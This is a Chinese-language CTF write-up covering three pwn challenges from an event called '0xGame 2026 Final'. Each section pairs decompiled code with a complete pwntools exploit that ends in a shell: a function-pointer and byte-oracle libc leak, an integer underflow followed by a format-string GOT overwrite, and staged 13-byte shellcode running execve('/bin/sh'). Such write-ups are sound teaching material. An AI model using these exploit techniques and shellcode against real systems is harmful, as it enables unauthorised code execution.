+++
date = '2026-12-07T22:00:59+08:00'
draft = false
title = '0xGame 2026 Final'
tags = ["pwn","Stack Pivot","Format","ret2shellcode","整数溢出"]
categories = ["CTF","WP"]
summary = ""
series = ["比赛WP"]
series_order = 6
+++

决赛都结束快一个半月了，终于有空复盘写wp了，太忙了  
被爆虐了呜呜~~

## login

### 基本信息

```c
int main(void)
{
  int result; // eax
  int v1; // [rsp+Ch] [rbp-4h] BYREF

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(_bss_start, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  init_users();
  while ( 2 )
  {
    puts("\n=== Byte Oracle ===");
    puts("1. Set data pointer");
    puts("2. Set output function");
    puts("3. Probe one byte (arbitrary read)");
    puts("4. Write one byte to writable buffer");
    puts("5. Login / compare");
    puts("6. Exit");
    printf("Choice: ");
    if ( (unsigned int)scanf("%d", &v1) != 1 )
      return 0;
    switch ( v1 )
    {
      case 1:
        set_data();
        continue;
      case 2:
        set_func();
        continue;
      case 3:
        probe_byte();
        continue;
      case 4:
        write_byte();
        continue;
      case 5:
        login();
        continue;
      default:
        result = 0;
        break;
    }
    break;
  }
  return result;
}
```

一道菜单题，给了 `5` 个选项

|选项|读入|检查|效果|
|---|---|---|---|
|1 Set data|idx, addr|`0<=idx<=9`|`users[idx][0] = addr`|
|2 Set func|idx, addr|`0<=idx<=9`|`users[idx][1] = addr`|
|3 Probe|idx, addr|`0<=idx<=9`|`oracle[0]=*(u8*)addr; oracle[1]=0; users[idx][0]=oracle`|
|4 Write byte|off, val|`0<=off<=63`|`writable[off]=(u8)val`|
|5 Login|idx, len, pw|`len<=255`|`strcmp(buf,data)`，相等则 `func(data)`|

所有边界检查都是严密的，没有 `off-by-one`、没有`栈溢出`。**漏洞不在“边界”，在“设计”**：程序主动提供了任意函数指针 + 任意参数

首先，`符号没 stripped`，直接 `readelf -sW` 就能看到全局变量：

```python
12: 0000000000401206    39 FUNC    LOCAL  DEFAULT   16 init_users
31: 00000000004040a0   160 OBJECT  GLOBAL DEFAULT   27 users
33: 0000000000404160    64 OBJECT  GLOBAL DEFAULT   27 writable
36: 0000000000404140     2 OBJECT  GLOBAL DEFAULT   27 oracle
```

---

本题全局变量：

```c
char *users[10][2];   // 0x4040a0，每项 16 字节：{ data 指针, func 指针 }
char oracle[2];       // 0x404140
char writable[64];    // 0x404160，唯一由我们控制的缓冲区
unsigned long probe_addr;
```

---

我们直接看 `login` ，可以发现 `Login success!` 之后可以去执行 `users[idx][1]` 处的函数，其参数为 `users[idx][0]` ，所以我们自然想到令 `users[idx][1]` 为 `system`，`users[idx][0]`为`/bin/sh`
接下来我们去看一下其他模块的功能

```c
void login(void)
{
  char s[264]; // [rsp+0h] [rbp-110h] BYREF
  unsigned int n0x100; // [rsp+108h] [rbp-8h] BYREF
  unsigned int idx; // [rsp+10Ch] [rbp-4h] BYREF

  printf("User id: ");
  scanf("%d", &idx);
  if ( idx <= 9 && users[idx][0] )
  {
    printf("Password length: ");
    scanf("%d", &n0x100);
    if ( n0x100 < 0x100 )
    {
      memset(s, 0, 0x100uLL);
      printf("Password: ");
      getchar();
      read(0, s, (int)n0x100);
      if ( !strcmp(s, users[idx][0]) )
      {
        puts("Login success!");
        ((void (__fastcall *)(char *))users[idx][1])(users[idx][0]);
      }
      else
      {
        puts("Wrong password!");
      }
    }
    else
    {
      puts("Illegal length!");
    }
  }
  else
  {
    puts("No such user!");
  }
}
```

---

初始设置一组 `users` ，可以发现给了一个默认密码，一个`puts`函数，后面可以利用`puts`去泄露`libc基址`

```c
void init_users(void)
{
  users[0][0] = "default_password";
  users[0][1] = (char *)&puts;
}
```

---

`set_data` 与 `set_func`选项是用来给每一组 `users[idx][0]` 和 `users[idx][1]` 分别赋值，可以用在泄露完 `puts` 地址算好 `libc基址` 后第二阶段将`users[0][1]` 填充为`system`，`users[0][0]`填充为`/bin/sh`

但是这里 `/bin/sh` 要填到一块内存空间，放到哪里呢？题目正好给了可写区域 `writable`，通过`write_byte`来写

```c
void set_data(void)
{
  __int64 v0; // [rsp+0h] [rbp-10h] BYREF
  int idx; // [rsp+Ch] [rbp-4h] BYREF

  printf("User id: ");
  scanf("%d", &idx);
  if ( (unsigned int)idx <= 9 )
  {
    printf("Data address (hex): ");
    scanf("%lx", &v0);
    users[idx][0] = (char *)v0;
  }
}
```

```c
void set_func(void)
{
  __int64 v0; // [rsp+0h] [rbp-10h] BYREF
  unsigned int idx; // [rsp+Ch] [rbp-4h] BYREF

  printf("User id: ");
  scanf("%d", &idx);
  if ( idx <= 9 )
  {
    printf("Function address (hex): ");
    scanf("%lx", &v0);
    users[idx][1] = (char *)v0;
  }
}
```

---

注意只能逐字节写入，所以EXP里面可能需要写个循环

```c
void write_byte(void)
{
  int v0; // [rsp+8h] [rbp-8h] BYREF
  unsigned int offset; // [rsp+Ch] [rbp-4h] BYREF

  printf("Offset (0-63): ");
  scanf("%d", &offset);
  if ( offset < 0x40 )
  {
    printf("Byte value (hex): ");
    scanf("%x", &v0);
    writable[offset] = v0;
  }
}
```

---

`probe_byte`选项看上去是用来泄露的，但是并没有输出函数，显然是用在第一阶段结合`login`里面的`puts`用来泄露的

```c
void probe_byte(void)
{
  unsigned int idx; // [rsp+4h] [rbp-Ch] BYREF
  char *probe_addr; // [rsp+8h] [rbp-8h] BYREF

  printf("User id: ");
  scanf("%d", &idx);
  if ( idx <= 9 )
  {
    printf("Address to read (hex): ");
    scanf("%lx", &probe_addr);
    ::probe_addr = (unsigned __int64)probe_addr;
    oracle[0] = *probe_addr;
    byte_404141[0] = 0;
    users[idx][0] = oracle;                     // users[0][0] = puts_got
  }
}
```

下面给出EXP

### EXP

```python
from pwn import *
#io = process("./pwn")
io = remote("challenge.ctf.x1ct34m.com",30301)
context.log_level = 'debug'
elf = ELF("./pwn")
libc = ELF("./libc.so.6")

users = 0x4040a0
writable = 0x404160
puts = users + 0x8

def menu(n):
    io.sendlineafter(b'Choice: ', str(n).encode())

def set_data(idx,addr):
    menu(1)
    io.sendlineafter(b'User id: ', str(idx).encode())
    io.sendlineafter(b'Data address (hex): ', hex(addr).encode())

def set_func(idx,addr):
    menu(2)
    io.sendlineafter(b'User id: ', str(idx).encode())
    io.sendlineafter(b'Function address (hex): ', hex(addr).encode())

def probe(idx,addr):
    menu(3)
    io.sendlineafter(b'User id: ',str(idx).encode())
    io.sendlineafter(b'Address to read (hex): ',hex(addr).encode())

def write(offset,data):
    for b in data:
        menu(4)
        io.sendlineafter(b'Offset (0-63): ',str(offset).encode())
        io.sendlineafter(b'Byte value (hex): ',hex(b).encode())
        offset += 1

def login(idx,pwd):
    menu(5)
    io.sendlineafter(b'User id: ',str(idx).encode())
    io.sendlineafter(b'Password length: ',str(len(pwd)).encode())
    io.sendlineafter(b'Password: ',pwd)
    return io.recvline()

def oracle_byte(addr):
    probe(0, addr)
    for guess in range(256):
        if b'Login success!' in login(0, bytes([guess])):
            return guess
        else:
            continue

raw = b''
for i in range(6):
    b = oracle_byte(puts + i)
    raw += bytes([b])
    log.info('puts_ptr[%d] = %#02x', i, b)
puts_addr = u64(raw.ljust(8, b'\x00'))
libc_base = puts_addr - libc.sym['puts']
log.success(f'puts = {hex(puts_addr)}')
log.success(f'puts = {hex(libc_base)}')

system = libc_base + libc.sym.system
write(0,b'/bin/sh\x00')
set_data(0,writable)
set_func(0,system)
login(0,b'/bin/sh\x00')

io.interactive()

```

## 2048

本道题考点有二：`整数溢出`和`格式化字符串漏洞`

### 基本信息

套了个2048的外壳

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  unsigned int seed; // eax
  char v5; // [rsp+6h] [rbp-Ah]
  char char_with_enter; // [rsp+7h] [rbp-9h]
  int v7; // [rsp+8h] [rbp-8h]

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  seed = time(0LL);
  srand(seed);
  v7 = 1;
LABEL_34:
  while ( v7 )
  {
    init_board();
    print_board();
    do
    {
      while ( 1 )
      {
        while ( 1 )
        {
          while ( 1 )
          {
            char_with_enter = get_char_with_enter();
            if ( char_with_enter == 113 || char_with_enter == 81 )
            {
              score -= 10;
              printf(format, (unsigned int)score);
              if ( (unsigned __int8)ask_yes_no(&unk_4030F8) != 1 )
                v7 = 0;
              goto LABEL_34;
            }
            if ( char_with_enter != 109 && char_with_enter != 77 )
              break;
            if ( (unsigned __int8)ask_yes_no(&unk_40311B) )
            {
              if ( (unsigned int)score <= 0xF4240 )
              {
                printf(&format_, (unsigned int)score);
                printf(&format__0);
                getchar();
                print_board();
              }
              else
              {
                vuln();
              }
            }
          }
          switch ( char_with_enter )
          {
            case 'w':
            case 'W':
              v5 = move_up();
              goto LABEL_26;
            case 's':
            case 'S':
              v5 = move_down();
              goto LABEL_26;
            case 'a':
            case 'A':
              v5 = move_left();
              goto LABEL_26;
          }
          if ( char_with_enter == 100 || char_with_enter == 68 )
            break;
          puts(&s_);
        }
        v5 = move_right();
LABEL_26:
        if ( v5 )
          break;
        puts(&s__0);
      }
      generate();
      print_board();
      if ( (unsigned __int8)check_win() )
        puts(asc_4031B8);
    }
    while ( !(unsigned __int8)check_game_over() );
    puts(asc_4031E8);
    printf(&format__1, (unsigned int)score);
    if ( (unsigned __int8)ask_yes_no(&unk_4030F8) != 1 )
      v7 = 0;
  }
  return 0;
}
```

进入`main`函数注意到`vuln`函数，里面显然是`格式化字符串漏洞`，所以我们只需要先进入`vuln`函数，然后再利用那`三次`格式化字符串漏洞：第一次泄露base基址，第二次改写`printf`的got表地址位`system`，第三次直接调用`system('/bin/sh')`,利用思路大体上模仿week1的fmt，注意好调整偏移量就好了

#### 整数溢出逻辑(Stage1)

 启动之后开始玩2048（怎么可能真让你玩）
 给了这5个指令：

```c
 操作: W(上)  A(左)  S(下)  D(右)  Q(退出)  M(magic)
```

- 如果选择M，会有一个判断。要求`score<= 0xF4240`，也就是`1000000`，这里并没有进行检查
- 而初始时`score`为`50`，打到这个分数简直天方夜谭，所以要进行一些魔法了
由于`score`是`无符号整型`，只能是正数，所以我们在给一个负数时，根据`补码与反码`的原理，会转化为一个很大的正数，从而进入vuln的第二阶段

```c
if ( (unsigned __int8)ask_yes_no(&unk_40311B) )
{
  if ( (unsigned int)score <= 0xF4240 )
  {
    printf(&format_, (unsigned int)score);
    printf(&format__0);
    getchar();
    print_board();
  }
  else
  {
    vuln();
  }
```

按Q退出扣10分，所以循环6次就变成负数了，然后执行`magic`

#### Fmt逻辑(Stage2)

```c
unsigned __int64 vuln()
{
  char buf[152]; // [rsp+0h] [rbp-A0h] BYREF
  unsigned __int64 v2; // [rsp+98h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("Congratulation! You win the 2048!");
  puts("Hope you find the bug instead get the score about 1000000");
  puts("Now tell me your name winner!");
  read(0, buf, 0x18uLL);
  printf(buf);
  puts("Tell us your Acceptance Speech!");
  read(0, buf, 0x88uLL);
  printf(buf);
  puts("Say goodbye to us");
  read(0, s, 8uLL);
  printf(s);
  return v2 - __readfsqword(0x28u);
}
```

给了`三次`读入的机会，其中只有前两次可以泄露。
很自然的想法是，在`第二次read`时将`printf的got表地址换为system的地址`，然后第三次输入`/bin/sh`就能拿shell了，那只能利用第一次的printf来泄露一个函数的真实地址计算`libc基址`了，我选择泄露`puts的地址`

### EXP

下面给出脚本

```python
from pwn import *
io = remote('challenge.ctf.x1ct34m.com',30391)
elf = ELF('./pwn')
libc = ELF('./libc.so.6')

def reduce():
    for i in range(6):
        io.recv()
        io.sendline(b'q')
        io.recv()
        io.sendline(b'y')

reduce()

# 进vuln
io.recv()
io.sendline(b'm')
io.recv()
io.sendline(b'y')

# vuln漏洞利用
ret = 0x40401a
io.recvuntil(b'Now tell me your name winner!')
io.send(b'/bin/sh;'+b'%8$saaaa' + p64(elf.got.puts) )
base = u64(io.recvuntil(b'\x7f')[-6:]+b'\x00\x00') - libc.sym.puts
#log.success(hex(base))

sys = base + libc.sym.system
mid = (sys >> 16) & 0xff
success(hex(mid))
low = sys & 0xffff
success(hex(low))

rdi = base + 0x2a3e5
pl2 = (f'%{mid}c%9$hhn' + f'%{low-mid}c%10$hn').encode()
pl2 = pl2.ljust(24,b'a')
pl2 += p64(elf.got.printf+2)
pl2 += p64(elf.got.printf)
pl2 = pl2.ljust(136,b'a')
io.recvuntil(b'Tell us your Acceptance Speech!')
io.send(pl2)
io.recvuntil(b'Say goodbye to us')
io.send(b'/bin/sh;')

io.interactive()

```

## shellcode_pro_max

### 基本信息
#### main() 的逻辑：

```c
p = mmap(0x114000, 0x1000, RWX, MAP_PRIVATE|MAP_ANON, -1, 0);
puts("shellcode:");
read(0, p, 0xd);            <-- 只给 13 字节
mprotect(p, 0x1000, PROT_EXEC);   <-- 写权限被收走（ 还留下执行）
((void (*)())p)();
```

进入 `shellcode` 时的寄存器，是 `main` 里刚刚设置好、而且 `syscall` 不会破坏的：

|寄存器|值|来源|
|---|---|---|
|`rax`|`p` (0x114000)|`12b4: call rax`|
|`rdi`|`p`|`12a0: mov rdi, rax ` → `call mprotect@plt`（glibc 包装层不动 rdi）|
|`rsi`|`0x1000`|`129b: mov esi, 1000h`|
|`rdx`|`4`|`1296: mov edx,4`|

所以 `13 字节`里要完成两件事：**把页重新变成可写**，再**读入更大的 shellcode**。

```c
.text:000000000000122E ; int __fastcall main(int argc, const char **argv, const char **envp)
.text:000000000000122E                 public main
.text:000000000000122E main            proc near               ; DATA XREF: _start+18↑o
.text:000000000000122E
.text:000000000000122E var_10          = qword ptr -10h
.text:000000000000122E buf             = qword ptr -8
.text:000000000000122E
.text:000000000000122E ; __unwind {
.text:000000000000122E                 endbr64
.text:0000000000001232                 push    rbp
.text:0000000000001233                 mov     rbp, rsp
.text:0000000000001236                 sub     rsp, 10h
.text:000000000000123A                 mov     eax, 0
.text:000000000000123F                 call    init
.text:0000000000001244                 mov     r9d, 0          ; offset
.text:000000000000124A                 mov     r8d, 0FFFFFFFFh ; fd
.text:0000000000001250                 mov     ecx, 22h ; '"'  ; flags
.text:0000000000001255                 mov     edx, 7          ; prot
.text:000000000000125A                 mov     esi, 1000h      ; len
.text:000000000000125F                 mov     edi, 114000h    ; addr
.text:0000000000001264                 call    _mmap
.text:0000000000001269                 mov     [rbp+buf], rax
.text:000000000000126D                 lea     rax, s          ; "shellcode:"
.text:0000000000001274                 mov     rdi, rax        ; s
.text:0000000000001277                 call    _puts
.text:000000000000127C                 mov     rax, [rbp+buf]
.text:0000000000001280                 mov     edx, 0Dh        ; nbytes
.text:0000000000001285                 mov     rsi, rax        ; buf
.text:0000000000001288                 mov     edi, 0          ; fd
.text:000000000000128D                 call    _read
.text:0000000000001292                 mov     rax, [rbp+buf]
.text:0000000000001296                 mov     edx, 4          ; prot
.text:000000000000129B                 mov     esi, 1000h      ; len
.text:00000000000012A0                 mov     rdi, rax        ; addr
.text:00000000000012A3                 call    _mprotect
.text:00000000000012A8                 mov     rax, [rbp+buf]
.text:00000000000012AC                 mov     [rbp+var_10], rax
.text:00000000000012B0                 mov     rax, [rbp+var_10]
.text:00000000000012B4                 call    rax
.text:00000000000012B6                 mov     eax, 0
.text:00000000000012BB                 leave
.text:00000000000012BC                 retn
.text:00000000000012BC ; } // starts at 122E
.text:00000000000012BC main            endp
```

#### 思路

- stage1 (13 字节)  : 先把页 `mprotect` 回 `RWX`，再 `read 15 字节 stage2`
- stage2 (15 字节)  : `read(0, p, 0xff)` 再跳回页首，读进 `stage3`
- stage3 (6 填充+shellcode) : `execve("/bin/sh")`

#### 关键点

- `prot` 用 `0xf`：Linux 通用 `arch_validate_prot` 只允许 R|W|X|SEM(=0x1|0x2|0x4|0x8)，0xf 合法，而被忽略的 PROT_SEM 不影响结果，页最终就是 `RWX`
- 同时 `rdx` 变成了 `0xf = 15`，正好当第二次 `read` 的长度（13+15 的骚操作基础）。

### EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')
#io = process("./pwn.pwn")
io = remote("challenge.ctf.x1ct34m.com",31020)
buf = 0x114000
io.recvuntil(b'shellcode:')
stage1 = asm('''
           mov  dl, 0xf      # rdx = 0xf (prot=R|W|X|SEM)
           push 0xa
           pop rax           # rax = 10 = mprotect
           syscall           # mprotect(0x114000, 0x1000, 0xf) -> RWX

           push rdi          # rdi 此刻仍是 mmap 的返回值 0x114000
           pop  rsi          # rsi = 0x114000
           xor  edi, edi     # fd = 0
           syscall           # read(0, 0x114000, 15)  mprotect成功会返回 rax=0
''')
#gdb.attach(io)
#pause()

io.send(stage1)

#gdb.attach(io)
#pause()
stage2 = asm('''
start:
            xor eax,eax
            mov dl,0xff
            syscall     # read(0, p, 0xff)，返回后 RIP = p+6
            .rept 7
            nop
            .endr
            jmp start
''')
io.send(stage2)

shellcode = asm(
    '''
    xor esi, esi
    push rsi
    mov rdi, 0x68732f6e69622f
    push rdi
    mov rdi, rsp
    xor edx, edx
    xor eax, eax
    mov al, 59
    syscall
    ''')
    
stage3 = b'\x90'*6 + shellcode
io.send(stage3)

io.interactive()

```

解释一下脚本

 **stage2（15 字节）**：`stage1` 恰好 `13` 字节，所以这条 `read` 返回后 **RIP = p+13**，stage2 的**第 13 字节处才是第一条被执行的指令**

**stage3** = 6 字节填充 + `execve("/bin/sh",0,0)`，因为 stage2 的 read 返回后落在 `p+6`